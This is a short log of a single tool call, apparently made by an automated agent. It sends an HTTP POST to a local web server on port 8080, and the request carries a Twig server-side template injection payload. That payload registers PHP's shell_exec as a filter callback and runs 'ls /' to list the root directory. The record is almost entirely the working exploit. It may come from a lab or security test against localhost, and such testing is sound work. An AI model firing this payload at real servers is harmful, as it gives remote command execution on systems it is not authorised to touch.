# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, shell_exec returns full output string; success when response contains directory listing of /","directly_call_identifier":"twig_ssti_shell_exec_ls_root","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback('shell_exec')}}{{_self.env.getFilter('ls /')}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8080/"}}
```

